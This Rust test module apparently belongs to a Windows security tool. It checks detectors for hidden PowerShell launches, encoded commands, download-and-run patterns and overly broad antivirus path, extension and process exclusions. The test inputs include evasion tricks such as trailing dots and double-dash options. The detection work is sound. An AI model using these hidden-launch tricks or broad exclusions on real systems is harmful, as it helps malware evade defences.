    fn trailing_dots_and_spaces_do_not_hide_a_program_name() {
        for command in [
            "powershell.exe. -w hidden",
            "powershell. -w hidden",
            r#""powershell.exe " -w hidden"#,
            r#"cmd. /c "pwsh.exe.. -w hidden""#,
        ] {
            assert!(launches_hidden_interpreter(command, None), "{command}");
        }
        assert_eq!(program_name(&path(r"C:\x\powershell.exe. ")), "powershell");
    }

    #[test]
    fn double_dash_options_are_read_as_pwsh_reads_them() {
        for command in ["pwsh --enc AAAA", "pwsh --w hidden"] {
            assert!(hidden_powershell(command, Some("powershell")), "{command}");
        }
        assert!(!hidden_powershell("pwsh -- -w hidden", Some("powershell")));
    }

    #[test]
    fn broad_path_exclusions() {
        let folders = SystemFolders::default();
        let broad = |value: &str| broad_exclusion(&folders, ExclusionKind::Path, value);
        for value in [
            r"C:\",
            "d:",
            "*",
            r"*:\",
            r"C:\*",
            r"C:\*\*",
            r" 'C:\Users\' ",
            "c:/windows/",
            r"C:\Windows\System32\*",
            r"C:\ProgramData",
            r"C:\Program Files (x86)",
            r"C:\Users\anna",
            r"C:\Users\Public",
            r"C:\Users\zoë\AppData",
            r"C:\Users\anna\AppData\Local",
            r"C:\Users\anna\AppData\Roaming",
            r"C:\Users\anna\AppData\Local\Temp",
            r"C:\Users\anna\Downloads",
            r"C:\Users\anna\Desktop",
            r"C:\Users\anna\Documents",
            r"C:\Users\*\AppData\x",
            r"C:\dev\a?\x",
            r"C:\dev\v1.*\x",
            r"C:\dev\*\bin\x",
            "%SystemDrive%",
            "%windir%",
            "%SystemRoot%",
            "%ProgramData%",
            "%AllUsersProfile%",
            "%ProgramFiles%",
            "%Public%",
            "%UserProfile%",
            "%AppData%",
            "%LocalAppData%",
            "%TEMP%",
            r"%Tmp%\",
            "*.exe",
            "a?.dll",
            r"C:\*.exe",
            r"C:\*.*",
            r"C:\Users\*.exe",
            r"C:\dev\*.exe",
            r"C:\dev\app\*.exe",
            r"C:\Windows\Temp\*.exe",
            r"C:\Users\anna\Downloads\*.ps1",
            r"%TEMP%\setup.*",
            r"C:\Windows\System32\*.Exe",
        ] {
            assert!(broad(value), "{value}");
        }
        for value in [
            "",
            "%",
            "%%",
            "%nope%",
            r"C:\dev",
            r"C:\dev\*.obj",
            "*.txt",
            r"C:\*.log",
            r"C:\Users\anna\dev\*.exe",
            r"C:\dev\app\out\*.exe",
            r"C:\dev\app\out\*\x",
            r"C:\Windows\Temp",
            r"C:\Program Files\App",
            r"C:\ProgramData\App",
            r"C:\Users\anna\dev",
            r"C:\Users\anna\Documents\project",
            r"%AppData%\App",
            "è:",
        ] {
            assert!(!broad(value), "{value}");
        }
        assert!(!broad(&r"a\".repeat(100_000)));
        assert!(broad(&format!("C:{}", r"\*".repeat(100_000))));
    }

    #[test]
    fn broad_extension_and_process_exclusions() {
        let folders = SystemFolders::default();
        for (kind, value, expected) in [
            (ExclusionKind::Extension, "exe", true),
            (ExclusionKind::Extension, ".PS1", true),
            (ExclusionKind::Extension, "*", true),
            (ExclusionKind::Extension, "e?e", true),
            (ExclusionKind::Extension, "obj", false),
            (ExclusionKind::Extension, "", false),
            (ExclusionKind::Process, "PowerShell.exe", true),
            (ExclusionKind::Process, r#""C:\x y\regasm.exe""#, true),
            (ExclusionKind::Process, "svchost", true),
            (ExclusionKind::Process, "*", true),
            (ExclusionKind::Process, "*.exe", true),
            (ExclusionKind::Process, r"C:\dev\*", false),
            (ExclusionKind::Process, r"C:\dev\*.exe", false),
            (ExclusionKind::Process, "compiler.exe", false),
            (ExclusionKind::Process, "", false),
        ] {
            assert_eq!(broad_exclusion(&folders, kind, value), expected, "{value}");
        }
    }

    #[test]
    fn very_long_and_odd_input_is_handled() {
        let long = "è 'a \" ^` -w ".repeat(300_000);
        assert!(!downloads_and_runs(&long));
        assert!(!downloads_and_runs(&"xiex iwr ".repeat(300_000)));
        assert!(!hidden_powershell(&long, Some("powershell")));
        assert!(!hidden_powershell(&long, None));
        assert!(!launches_hidden_interpreter(&long, None));
        assert!(!hidden_powershell(&"powershell ".repeat(100_000), None));
    }
}
